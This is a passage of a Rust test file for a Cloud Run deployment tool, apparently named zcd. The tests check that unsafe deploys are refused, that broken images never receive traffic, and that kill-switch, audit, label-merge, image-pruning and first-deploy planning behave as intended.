/// A person and CI are both refused before anything is built.
#[test]
fn services_with_unknown_containers_are_refused() {
    for caller in [Caller::Human, Caller::Ci] {
        let world = World::new();
        let mut service = app_service(labels(&[("zcd-project", "blog")]));
        service.unexpected_containers = vec!["proxy".into()];
        world.run.insert_service(service);
        let trigger = match caller {
            Caller::Human => Trigger::Manual,
            Caller::Ci => Trigger::Push,
        };
        let err = failed(run_deploy(
            &world,
            world.ports(),
            &request(caller, trigger),
            T0,
        ));
        assert!(
            matches!(&err, DeployError::UnexpectedContainers { containers, .. } if containers == &["proxy"]),
            "{err:?}"
        );
        assert_eq!(err.exit_code(), 1);
        assert!(err.to_string().contains("proxy"), "{err}");
        assert_eq!(world.mutations(), Vec::<String>::new());
    }
}

/// A service behind the maintenance filter (a move to or from a paid project is under way) is
/// never deployed to: the new template would silently drop the filter. The filter alone, the
/// label alone and both refuse with exit 23 for a person and for CI.
#[test]
fn services_in_maintenance_mode_are_refused() {
    let cases = [
        (true, false, "maintenance filter zcd-maintenance"),
        (false, true, "label zcd-maintenance=on"),
        (
            true,
            true,
            "label zcd-maintenance=on, and its revision runs",
        ),
    ];
    for ((filter, label, why), caller) in cases
        .into_iter()
        .flat_map(|case| [(case, Caller::Human), (case, Caller::Ci)])
    {
        let world = World::new();
        let mut pairs = vec![("zcd-project", "blog")];
        if label {
            pairs.push(("zcd-maintenance", "on"));
        }
        let mut service = app_service(labels(&pairs));
        if filter {
            service.sidecars = vec![FILTER_CONTAINER.into()];
        }
        world.run.insert_service(service);
        let trigger = match caller {
            Caller::Human => Trigger::Manual,
            Caller::Ci => Trigger::Push,
        };
        let err = failed(run_deploy(
            &world,
            world.ports(),
            &request(caller, trigger),
            T0,
        ));
        assert!(
            matches!(&err, DeployError::InMaintenance { service, .. } if service == "blog"),
            "{err:?}"
        );
        assert_eq!(err.exit_code(), EXIT_MAINTENANCE);
        let text = err.to_string();
        assert!(text.contains("maintenance mode"), "{text}");
        assert!(text.contains(why), "{text}");
        assert!(text.contains("Nothing was built or changed"), "{text}");
        assert_eq!(world.mutations(), Vec::<String>::new());
        assert!(world.builder.calls().is_empty(), "nothing was built");
    }
}

/// Puts containers next to the app's while the candidate's tag URL is probed, as someone
/// editing the service mid-deploy would.
struct ContainersOnProbe<'a> {
    inner: &'a FakeHttpProbe,
    run: &'a FakeRun,
    sidecars: Vec<String>,
    unexpected: Vec<String>,
}

#[async_trait]
impl HttpProbe for ContainersOnProbe<'_> {
    async fn get(&self, request: &HttpProbeRequest) -> Result<HttpProbeResponse, PortError> {
        if let Some(mut service) = self.run.service(&app_name()) {
            service.sidecars = self.sidecars.clone();
            service.unexpected_containers = self.unexpected.clone();
            self.run.insert_service(service);
        }
        self.inner.get(request).await
    }
}

/// Found on a re-read after the candidate exists, the refusal says where the deploy stopped,
/// not that nothing was built.
#[test]
fn containers_found_mid_deploy_name_the_stage() {
    for (sidecars, unexpected) in [
        (vec![FILTER_CONTAINER.to_owned()], Vec::new()),
        (Vec::new(), vec!["proxy".to_owned()]),
    ] {
        let world = World::new();
        let probe = ContainersOnProbe {
            inner: &world.probe,
            run: &world.run,
            sidecars: sidecars.clone(),
            unexpected: unexpected.clone(),
        };
        let err = failed(run_deploy(
            &world,
            world.ports_with(&world.run, &probe),
            &request(Caller::Human, Trigger::Manual),
            T0,
        ));
        if sidecars.is_empty() {
            assert!(
                matches!(&err, DeployError::UnexpectedContainers { .. }),
                "{err:?}"
            );
            assert_eq!(err.exit_code(), 1);
        } else {
            assert!(matches!(&err, DeployError::InMaintenance { .. }), "{err:?}");
            assert_eq!(err.exit_code(), EXIT_MAINTENANCE);
        }
        let text = err.to_string();
        assert!(
            text.contains("Found before the traffic switch; the deploy stopped there"),
            "{text}"
        );
        assert!(!text.contains("Nothing was built"), "{text}");
        assert_eq!(world.traffic_switches(), 0);
    }
}

#[test]
fn foreign_services_and_the_kill_switch_name_are_refused() {
    let world = World::new();
    world
        .run
        .insert_service(app_service(labels(&[("zcd-project", "shop")])));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::ForeignService { .. }), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    let world = World::new();
    let mut ks = request(Caller::Human, Trigger::Manual);
    ks.manifest.name = "zcd-killswitch".into();
    let err = failed(run_deploy(&world, world.ports(), &ks, T0));
    assert!(matches!(err, DeployError::Invalid(_)), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    let world = World::new();
    let mut dispatch = request(Caller::Human, Trigger::Manual);
    dispatch.manifest.name = "zcd-dispatch".into();
    let err = failed(run_deploy(&world, world.ports(), &dispatch, T0));
    assert!(
        matches!(&err, DeployError::Invalid(message) if message.contains("scheduled rebuilds")),
        "{err:?}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());
}

// ---------------------------------------------------------------------------------------------
// A broken image never gets traffic
// ---------------------------------------------------------------------------------------------

#[test]
fn an_image_failing_the_local_smoke_run_gets_no_revision_and_is_deleted() {
    let world = World::new();
    world.smoke.set_result(
        "europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog:r1794045600",
        Err(PortError::FailedPrecondition {
            message: "no 200 within 60 s".into(),
        }),
    );
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::SmokeFailed { .. }), "{err:?}");
    assert!(
        !world.run.calls().iter().any(|call| matches!(
            call,
            RunCall::UpdateTemplate { .. } | RunCall::SetTraffic { .. }
        )),
        "{:?}",
        world.run.calls()
    );
    assert!(
        world
            .ar
            .calls()
            .iter()
            .any(|call| matches!(call, ArCall::DeleteImage { .. }))
    );
    let digests: Vec<String> = world.blog_images().into_iter().map(|i| i.digest).collect();
    assert_eq!(digests, [OLD_DIGEST]);
}

#[test]
fn a_candidate_that_fails_to_start_gets_no_traffic() {
    let world = World::new();
    let failing = AfterPatch {
        inner: &world.run,
        after_patch: Box::new(|run, template| {
            let revision = template.revision.clone().expect("named candidate");
            run.simulate_revision_failed(
                &RevisionName {
                    service: app_name(),
                    revision,
                },
                "Container failed to start and listen on PORT=80",
            );
        }),
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&failing, &world.probe),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::SmokeFailed { .. }), "{err:?}");
    assert!(err.to_string().contains("failed to start"), "{err}");
    assert_eq!(world.traffic_switches(), 0);
    assert!(world.probe.calls().is_empty());
    // All traffic still on the old revision.
    let service = world.run.service(&app_name()).expect("service");
    let serving: Vec<_> = service
        .traffic
        .iter()
        .filter(|status| status.target.percent > 0)
        .map(|status| status.target.revision.clone())
        .collect();
    assert_eq!(serving, [TrafficRevision::Named("blog-r1".into())]);

    // The operation itself fails (Cloud Run's usual answer for an image that does not start).
    let world = World::new();
    world.run.fail_next(
        |call| matches!(call, RunCall::UpdateTemplate { .. }),
        PortError::FailedPrecondition {
            message: "Revision 'blog-r1794045600' is not ready and cannot serve traffic".into(),
        },
    );
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::Port { .. }), "{err:?}");
    assert_eq!(world.traffic_switches(), 0);
}

#[test]
fn a_candidate_failing_the_tag_url_smoke_test_gets_no_traffic() {
    let world = World::new();
    world.probe.set_response(TAG_URL, http_response(502, &[]));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::SmokeFailed { .. }), "{err:?}");
    assert!(err.to_string().contains("HTTP 502"), "{err}");
    assert_eq!(world.traffic_switches(), 0);
    assert_eq!(world.probe.calls().len(), 4, "retried 5xx");
    assert_eq!(world.pause.pauses().len(), 3);

    // A 404 is an answer of the app itself: no retry, no traffic.
    let world = World::new();
    world.probe.set_response(TAG_URL, http_response(404, &[]));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(err.to_string().contains("HTTP 404"), "{err}");
    assert_eq!(world.probe.calls().len(), 1);
    assert_eq!(world.traffic_switches(), 0);
}

// ---------------------------------------------------------------------------------------------
// The kill switch trips while the deploy runs
// ---------------------------------------------------------------------------------------------

#[test]
fn a_kill_switch_closing_the_service_during_the_patch_stops_the_deploy() {
    let world = World::new();
    let closing = AfterPatch {
        inner: &world.run,
        after_patch: Box::new(|run, _| run.simulate_ingress_change(&app_name(), Ingress::Internal)),
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&closing, &world.probe),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
    assert!(matches!(err, DeployError::Closed { .. }), "{err:?}");
    assert_eq!(world.traffic_switches(), 0);
    // The PATCH never carried ingress, and nothing reopened the service afterwards.
    assert!(
        !world
            .run
            .calls()
            .iter()
            .any(|call| matches!(call, RunCall::SetIngress { .. }))
    );
    assert_eq!(
        world.run.service(&app_name()).expect("service").ingress,
        Ingress::Internal
    );

    // The mirror label says 50 after the operation: stop as well.
    let world = World::new();
    let mirrored = AfterPatch {
        inner: &world.run,
        after_patch: Box::new(|run, _| run.insert_service(killswitch(Some("50")))),
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&mirrored, &world.probe),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
    assert!(matches!(err, DeployError::Stopped { .. }), "{err:?}");
    assert_eq!(world.traffic_switches(), 0);
}

#[test]
fn a_deploy_sets_service_level_scaling_back_to_automatic_without_kept_instances() {
    let world = World::new();
    // Set by hand (`gcloud run services update --min`): billed around the clock.
    world.run.simulate_scaling_change(
        &app_name(),
        ServiceScaling {
            manual: true,
            min_instances: 0,
            max_instances: Some(20),
            manual_instances: Some(3),
        },
    );
    deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    let service = world.run.service(&app_name()).expect("service");
    // Automatic, nothing kept; the service-level maximum it had stays.
    assert_eq!(
        service.scaling,
        ServiceScaling {
            max_instances: Some(20),
            ..ServiceScaling::default()
        }
    );
    assert_eq!(service.scaling.always_on(), 0);
    // Through the template PATCH only: no separate scaling call, ingress never sent.
    assert!(!world.run.calls().iter().any(|call| matches!(
        call,
        RunCall::SetScaling { .. } | RunCall::SetIngress { .. }
    )));
}

#[test]
fn the_state_is_read_again_right_before_the_traffic_switch() {
    let world = World::new();
    let tripping = TripOnProbe {
        inner: &world.probe,
        objects: &world.objects,
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&world.run, &tripping),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
    assert!(
        err.to_string().contains("before the traffic switch"),
        "{err}"
    );
    assert_eq!(world.traffic_switches(), 0);
}

// ---------------------------------------------------------------------------------------------
// Labels, audit, prune
// ---------------------------------------------------------------------------------------------

#[test]
fn the_label_merge_keeps_foreign_labels() {
    let world = World::new();
    // A service without zcd-project (made before zcd labelled it), with labels of other tools
    // and the kill switch's mirror.
    world.run.insert_service(app_service(labels(&[
        ("team", "web"),
        ("managed-by", "terraform"),
        ("zcd-prev-ingress", "all"),
    ])));
    // Without --adopt such a service is refused before anything is built (a human decides).
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::Unlabelled { .. }), "{err:?}");
    assert!(err.to_string().contains("--adopt"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    // CI never adopts, even when asked.
    let adopt_in_ci = DeployRequest {
        adopt: true,
        ..request(Caller::Ci, Trigger::Push)
    };
    let err = failed(run_deploy(&world, world.ports(), &adopt_in_ci, T0));
    assert!(matches!(err, DeployError::Unlabelled { .. }), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    let adopt = DeployRequest {
        adopt: true,
        ..request(Caller::Human, Trigger::Manual)
    };
    let report = deployed(run_deploy(&world, world.ports(), &adopt, T0));
    let expected = labels(&[
        ("team", "web"),
        ("managed-by", "terraform"),
        ("zcd-prev-ingress", "all"),
        ("zcd-project", "blog"),
    ]);
    let writes: Vec<Labels> = world
        .run
        .calls()
        .into_iter()
        .filter_map(|call| match call {
            RunCall::SetLabels { labels, .. } => Some(labels),
            _ => None,
        })
        .collect();
    assert_eq!(
        writes,
        std::slice::from_ref(&expected),
        "one full-map write"
    );
    assert_eq!(
        world.run.service(&app_name()).expect("service").labels,
        expected
    );
    assert!(
        report.notes.iter().any(|note| note.contains("--adopt")),
        "{:?}",
        report.notes
    );

    // Already labelled: no label write at all.
    let world = World::new();
    deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(
        !world
            .run
            .calls()
            .iter()
            .any(|call| matches!(call, RunCall::SetLabels { .. }))
    );
}

#[test]
fn audit_errors_stop_before_traffic_and_warnings_do_not() {
    let world = World::new();
    world
        .audit
        .report(AuditSeverity::Warning, "egress-billed-region");
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert_eq!(
        report.notes,
        ["audit warning: egress-billed-region: egress-billed-region found"]
    );
    assert_eq!(
        *world.audit.calls.lock().expect("lock"),
        [(project_id(), true)],
        "CI profile in CI"
    );

    let world = World::new();
    world
        .audit
        .report(AuditSeverity::Warning, "egress-billed-region");
    world
        .audit
        .report(AuditSeverity::Error, "container-scanning-enabled");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::Audit { .. }), "{err:?}");
    assert!(
        err.to_string().contains("container-scanning-enabled"),
        "{err}"
    );
    assert_eq!(world.traffic_switches(), 0);
}

#[test]
fn three_deploys_in_a_row_leave_at_most_two_images() {
    let world = World::new();
    let mut digests = Vec::new();
    for (index, now) in [T0, T0 + 60, T0 + 120].into_iter().enumerate() {
        let report = deployed(run_deploy(
            &world,
            world.ports(),
            &request(Caller::Human, Trigger::Push),
            now,
        ));
        let digest = report
            .image
            .rsplit_once('@')
            .map(|(_, digest)| digest.to_owned())
            .expect("pinned by digest");
        digests.push(digest);
        let images = world.blog_images();
        assert!(images.len() <= 2, "after deploy {}: {images:#?}", index + 1);
        assert!(images.iter().any(|image| image.digest == digests[index]));
    }
    // The serving image and its predecessor (the rollback target) are the two kept.
    let mut kept: Vec<String> = world.blog_images().into_iter().map(|i| i.digest).collect();
    kept.sort();
    let mut expected = vec![digests[1].clone(), digests[2].clone()];
    expected.sort();
    assert_eq!(kept, expected);
    // Other packages are never touched.
    assert!(world.ar.calls().iter().all(|call| match call {
        ArCall::DeleteImage { package, .. } => package == "blog",
        _ => true,
    }));
}

// ---------------------------------------------------------------------------------------------
// First deploy: a plan
// ---------------------------------------------------------------------------------------------

fn without_app(world: World) -> World {
    block_on(world.run.delete_service(&app_name())).expect("deleted");
    world.run.clear_calls();
    world
}

#[test]
fn a_first_deploy_is_a_plan_and_apply_creates_a_public_service() {
    let world = without_app(World::new());
    let outcome = run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    )
    .expect("planned");
    let DeployOutcome::Planned { spec, stored } = outcome else {
        panic!("expected a plan, got {outcome:?}");
    };
    // Planning only reads: nothing built, nothing created.
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(matches!(stored.plan.body, PlanBody::Deploy(_)));
    assert_eq!(stored.plan.body.kind(), "deploy");
    let steps = spec.steps().join("\n");
    assert!(
        steps.contains("grant roles/run.invoker to allUsers on blog"),
        "{steps}"
    );
    assert!(
        steps.contains("zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com"),
        "{steps}"
    );
    assert_eq!(world.plans.len(), 1);

    let reports = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect("applied");
    assert_eq!(reports.len(), 1, "no [preview]: only the app");
    assert!(reports[0].created);
    assert_eq!(reports[0].password, None);
    assert!(world.plans.is_empty(), "plan removed after apply");
    let calls = world.run.calls();
    let created = calls
        .iter()
        .position(|call| matches!(call, RunCall::CreateService { .. }))
        .expect("service created");
    let public = calls
        .iter()
        .position(|call| {
            matches!(call, RunCall::AddIamBinding { role, member, .. }
                if role == "roles/run.invoker" && member.0 == "allUsers")
        })
        .expect("allUsers invoker granted");
    assert!(created < public);
    let RunCall::CreateService { spec, .. } = &calls[created] else {
        unreachable!();
    };
    assert_eq!(spec.ingress, Ingress::All);
    assert_eq!(spec.labels, labels(&[("zcd-project", "blog")]));
    assert_eq!(
        spec.template.service_account,
        "zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com"
    );
    for key in METRIC_LABELS {
        assert!(spec.template.labels.contains_key(key), "{key}");
    }
    assert_eq!(
        world.probe.calls(),
        [HttpProbeCall::Get(HttpProbeRequest {
            url: SERVICE_URL.into(),
            basic_auth: None,
        })]
    );
    // The plan is gone: applying it again is refused.
    assert!(
        block_on(apply_deploy(
            world.ports(),
            &world.plans,
            &stored.id,
            None,
            at(T0 + 40)
        ))
        .is_err()
    );
}

#[test]
fn a_first_deploy_plan_goes_stale_when_the_service_appears_and_ci_never_creates() {
    let world = without_app(World::new());
    let DeployOutcome::Planned { stored, .. } = run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    )
    .expect("planned") else {
        panic!("expected a plan");
    };
    world
        .run
        .insert_service(app_service(labels(&[("zcd-project", "blog")])));
    world.run.clear_calls();
    let err = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect_err("drift");
    assert!(err.to_string().contains("stale"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    // A plan of another kind or an unknown id is refused before anything runs.
    let unknown = PlanId::parse(&"0".repeat(64)).expect("id");
    assert!(
        block_on(apply_deploy(
            world.ports(),
            &world.plans,
            &unknown,
            None,
            at(T0)
        ))
        .is_err()
    );

    let world = without_app(World::new());
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert!(matches!(err, DeployError::CreateInCi { .. }), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.plans.is_empty());
}

#[test]
fn local_smoke_measurements_become_the_cold_start_and_peak_labels() {
    let world = World::new();
    world.smoke.set_result(
        "europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog:r1794045600",
        Ok(LocalSmokeResult {
            cold_start: Duration::from_millis(1234),
            peak_memory_bytes: 100 * 1024 * 1024,
        }),
    );
    world.builder.set_app_image_bytes(12_400_000);
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(report.labels["zcd-cold-ms"], "1234");
    assert_eq!(report.labels["zcd-peak-mib"], "100");
    assert_eq!(report.labels["zcd-image-mb"], "12");
    assert_eq!(report.labels["zcd-trigger"], "manual");
    // The smoke run requested the route prefix on the manifest port.
    let calls = world.smoke.calls();
    let [zcd_testkit::LocalSmokeCall::Smoke(spec)] = calls.as_slice() else {
        panic!("one smoke run: {calls:?}");
    };
    assert_eq!((spec.port, spec.path.as_str()), (80, "/blog/"));
}

// ---------------------------------------------------------------------------------------------
// The real audit rules inside a deploy
// ---------------------------------------------------------------------------------------------

/// The read-only fakes the audit needs besides the deploy's own (CI profile: none is called).
#[derive(Default)]
struct AuditOnly {
    hosting: zcd_testkit::FakeHosting,
    billing: zcd_testkit::FakeBilling,
    budgets: zcd_testkit::FakeBudgets,
    buckets: zcd_testkit::FakeBuckets,
    monitoring: zcd_testkit::FakeMonitoring,
    service_usage: zcd_testkit::FakeServiceUsage,
    logging: zcd_testkit::FakeLogging,
    compute: zcd_testkit::FakeCompute,
    iam: zcd_testkit::FakeIam,
    wif: zcd_testkit::FakeWorkloadIdentity,
    scheduler: zcd_testkit::FakeScheduler,
}

fn rules_audit<'a>(world: &'a World, only: &'a AuditOnly) -> RulesAudit<'a> {
    let manifest = Manifest::from_toml_str(MANIFEST).expect("manifest");
    RulesAudit {
        ports: AuditPorts {
            projects: &world.projects,
            run: &world.run,
            hosting: &only.hosting,
            billing: &only.billing,
            budgets: &only.budgets,
            ar: &*world.ar,
            objects: &world.objects,
            buckets: &only.buckets,
            monitoring: &only.monitoring,
            service_usage: &only.service_usage,
            logging: &only.logging,
            compute: &only.compute,
            iam: &only.iam,
            wif: &only.wif,
            secrets: &world.secrets,
            scheduler: &only.scheduler,
            http: &world.probe,
            firestore: None,
            cloudsql: None,
        },
        local: LocalFacts {
            manifest: Some(manifest),
            nginx_configs: vec![SourceFile {
                path: "zcd-nginx.conf".into(),
                content: "server {\n    rewrite ^/blog(?:/(.*))?$ /$1 last;\n}\n".into(),
            }],
            zcd_version: "0.1.0".into(),
            github_actions: true,
            ..LocalFacts::default()
        },
        now: at(T0),
    }
}

fn template_with(image: String, min: u32, max: u32, account: &str) -> RevisionTemplate {
    RevisionTemplate {
        revision: None,
        image,
        port: 8080,
        memory: "256Mi".into(),
        cpu: 1,
        min_instances: min,
        max_instances: max,
        concurrency: None,
        request_timeout: None,
        service_account: format!("{account}@zcd-home-4f2a1c.iam.gserviceaccount.com"),
        env: Vec::new(),
        labels: Labels::new(),
        vpc_egress: None,
        cloudsql_instances: Vec::new(),
        sidecars: Vec::new(),
    }
}

/// Replaces the seeded kill switch with one the audit can check (template, readiness), with
/// `ingress` (`Internal` when converged).
fn audited_killswitch(world: &World, ingress: Ingress) {
    let killswitch_name = killswitch_service(&project_id());
    block_on(world.run.delete_service(&killswitch_name)).expect("delete");
    block_on(world.run.create_service(
        &killswitch_name,
        &NewService {
            template: template_with(
                "us-central1-docker.pkg.dev/zcd-home-4f2a1c/zcd-system/killswitch@sha256:00".into(),
                0,
                1,
                "zcd-killswitch",
            ),
            ingress,
            labels: labels(&[("zcd-ks-level", "0")]),
        },
    ))
    .expect("kill switch");
    world.run.clear_calls();
}

/// `count` image versions of `package` in `zcd-apps`.
fn push_versions(world: &World, package: &str, count: u8) {
    for n in 0..count {
        world.ar.push_image(
            &repository(),
            DockerImage {
                package: package.into(),
                digest: format!("sha256:{package}{n}"),
                tags: Vec::new(),
                size_bytes: 10_000_000,
                uploaded_at: UNIX_EPOCH,
            },
        );
    }
}

/// Fakes of the audit's own reads (the deploy keeps its world) that answer 403 (or another
/// error) to everything.
#[derive(Default)]
struct DeniedReads {
    projects: FakeProjects,
    run: FakeRun,
    ar: FakeAr,
    objects: FakeStateStore,
    secrets: FakeSecrets,
    http: FakeHttpProbe,
}

impl DeniedReads {
    fn new() -> Self {
        Self::failing(|| PortError::PermissionDenied {
            message: "the CI identity lacks the permission".into(),
        })
    }

    fn failing(error: fn() -> PortError) -> Self {
        let reads = Self::default();
        for _ in 0..64 {
            reads.projects.fail_next(|_| true, error());
            reads.run.fail_next(|_| true, error());
            reads.ar.fail_next(|_| true, error());
            reads.objects.fail_next(|_| true, error());
            reads.secrets.fail_next(|_| true, error());
            reads.http.fail_next(|_| true, error());
        }
        reads
    }
}

#[test]
fn a_ci_deploy_goes_on_when_every_read_of_its_audit_is_denied() {
    let world = World::new();
    audited_killswitch(&world, Ingress::Internal);
    let only = AuditOnly::default();
    let denied = DeniedReads::new();
    let mut audit = rules_audit(&world, &only);
    audit.ports = AuditPorts {
        projects: &denied.projects,
        run: &denied.run,
        ar: &denied.ar,
        objects: &denied.objects,
        secrets: &denied.secrets,
        http: &denied.http,
        ..audit.ports
    };
    let ports = DeployPorts {
        audit: &audit,
        ..world.ports()
    };
    let report = deployed(run_deploy(
        &world,
        ports,
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert_eq!(world.traffic_switches(), 1);
    // Skipped rules print nothing; the audit asked, and was refused, but did not block.
    assert!(
        report.notes.iter().all(|note| !note.contains("error")),
        "{:?}",
        report.notes
    );
    assert!(!denied.projects.calls().is_empty(), "the audit did read");
    assert!(
        denied
            .projects
            .calls()
            .iter()
            .all(|call| matches!(call, zcd_testkit::ProjectsCall::GetProject(_))),
        "no project IAM policy read from CI: {:?}",
        denied.projects.calls()
    );
}

#[test]
fn a_ci_deploy_goes_on_when_its_audit_reads_get_another_403() {
    // Not a permission problem: an API switched off, billing off or linked moments ago. The
    // rules that need those reads are unknown; unknown never stops a deploy.
    let errors: [fn() -> PortError; 2] = [
        || PortError::ServiceDisabled {
            service: "run".into(),
            project: "zcd-home-4f2a1c".into(),
        },
        || PortError::BillingDisabled {
            message: "The billing account for the owning project is disabled".into(),
        },
    ];
    for error in errors {
        let world = World::new();
        audited_killswitch(&world, Ingress::Internal);
        let only = AuditOnly::default();
        let failing = DeniedReads::failing(error);
        let mut audit = rules_audit(&world, &only);
        audit.ports = AuditPorts {
            projects: &failing.projects,
            run: &failing.run,
            ar: &failing.ar,
            objects: &failing.objects,
            secrets: &failing.secrets,
            http: &failing.http,
            ..audit.ports
        };
        let ports = DeployPorts {
            audit: &audit,
            ..world.ports()
        };
        let report = deployed(run_deploy(
            &world,
            ports,
            &request(Caller::Ci, Trigger::Push),
            T0,
        ));
        assert_eq!(world.traffic_switches(), 1);
        assert!(
            report.notes.iter().all(|note| !note.contains("error")),
            "{:?}",
            report.notes
        );
        assert!(!failing.run.calls().is_empty(), "the audit did read");
    }
}

#[test]
fn the_audit_of_a_deploy_reads_firestore_only_for_an_api_firestore_app() {
    let world = World::new();
    let only = AuditOnly::default();
    let firestore = zcd_testkit::FakeFirestore::new();
    let mut audit = rules_audit(&world, &only);
    audit.ports.firestore = Some(&firestore);
    world.projects.clear_calls();
    // A person's deploy of a static app: no Firestore request, no project IAM policy read.
    block_on(audit.audit(&project_id(), "blog", false)).expect("audit");
    assert!(firestore.calls().is_empty(), "{:?}", firestore.calls());
    assert!(
        !world
            .projects
            .calls()
            .iter()
            .any(|call| matches!(call, ProjectsCall::GetIamPolicy(_)))
    );
    audit.local.manifest = Some(
        Manifest::from_toml_str(
            &MANIFEST.replace("recipe = \"static\"", "recipe = \"api-firestore\""),
        )
        .expect("manifest"),
    );
    block_on(audit.audit(&project_id(), "blog", false)).expect("audit");
    assert!(
        firestore
            .calls()
            .iter()
            .any(|call| matches!(call, zcd_testkit::FirestoreCall::ListDatabases(_)))
    );
}

#[test]
fn the_real_audit_rules_stop_a_deploy_on_errors_only() {
    let world = World::new();
    audited_killswitch(&world, Ingress::Internal);
    let only = AuditOnly::default();
    let audit = rules_audit(&world, &only);
    let ports = DeployPorts {
        audit: &audit,
        ..world.ports()
    };
    // Three CI deploys in a row: the new image is pushed before the audit, and the prune runs
    // first, so the `images` rule (at most 2 versions) never stops a regular deploy.
    for now in [T0, T0 + 60, T0 + 120] {
        let report = deployed(run_deploy(
            &world,
            ports,
            &request(Caller::Ci, Trigger::Push),
            now,
        ));
        // Warnings are printed, never fatal (the run.app page has no `public` Cache-Control).
        assert!(
            report
                .notes
                .iter()
                .all(|note| note.starts_with("audit warning: ")),
            "{:?}",
            report.notes
        );
    }
    assert_eq!(world.traffic_switches(), 3);
    assert!(world.blog_images().len() <= 2);

    // An error about another service (min-instances 1) is printed, but does not stop the deploy
    // of this one.
    block_on(world.run.create_service(
        &ServiceName {
            service: "warm".into(),
            ..app_name()
        },
        &NewService {
            template: template_with(old_image(), 1, 2, "zcd-run"),
            ingress: Ingress::Internal,
            labels: Labels::new(),
        },
    ))
    .expect("warm service");
    let report = deployed(run_deploy(
        &world,
        ports,
        &request(Caller::Ci, Trigger::Push),
        T0 + 180,
    ));
    assert!(
        report.notes.iter().any(|note| note.starts_with(
            "audit warning: min-instances: service warm (europe-west1): min-instances is 1"
        ) && note
            .ends_with("(does not stop the deploy of blog; `zcd audit` shows the fix)")),
        "{:?}",
        report.notes
    );
    assert_eq!(world.traffic_switches(), 4);

    // A project-wide error the CI identity can see (a kill switch open to the internet) stops
    // the next deploy before any traffic moves (the swap clears the recorded calls).
    audited_killswitch(&world, Ingress::All);
    let err = failed(run_deploy(
        &world,
        ports,
        &request(Caller::Ci, Trigger::Push),
        T0 + 240,
    ));
    let DeployError::Audit { errors } = &err else {
        panic!("expected an audit refusal, got {err:?}");
    };
    assert_eq!(errors.len(), 1, "{errors:?}");
    assert!(errors[0].starts_with("kill-switch: "), "{errors:?}");
    assert_eq!(world.traffic_switches(), 0, "no traffic moved");
}

#[test]
fn a_persons_deploy_reminds_of_a_raised_budget_until_zcd_init() {
    use zcd_core::ports::{
        BillingAccountId, BillingInfo, Budget, BudgetName, CreditTypesTreatment, Money,
    };
    use zcd_core::reconcile::deploy::AuditSeverity;
    let world = World::new();
    let account = BillingAccountId("000000-000000-000000".into());
    let only = AuditOnly {
        billing: zcd_testkit::FakeBilling::new().with_link(BillingInfo {
            project: project_id(),
            account: Some(account.clone()),
            enabled: true,
        }),
        budgets: zcd_testkit::FakeBudgets::new().with_budget(
            account,
            Budget {
                name: BudgetName("billingAccounts/000000-000000-000000/budgets/b1".into()),
                display_name: format!("zcd budget {}", project_id()),
                amount: Some(Money {
                    currency_code: "EUR".into(),
                    units: 3,
                    nanos: 0,
                }),
                projects: vec![NUMBER],
                threshold_percents: vec![50, 100],
                credit_types: CreditTypesTreatment::IncludeAll,
                pubsub_topic: Some(format!("projects/{}/topics/zcd-ks-budget", project_id())),
            },
        ),
        ..AuditOnly::default()
    };
    let audit = rules_audit(&world, &only);
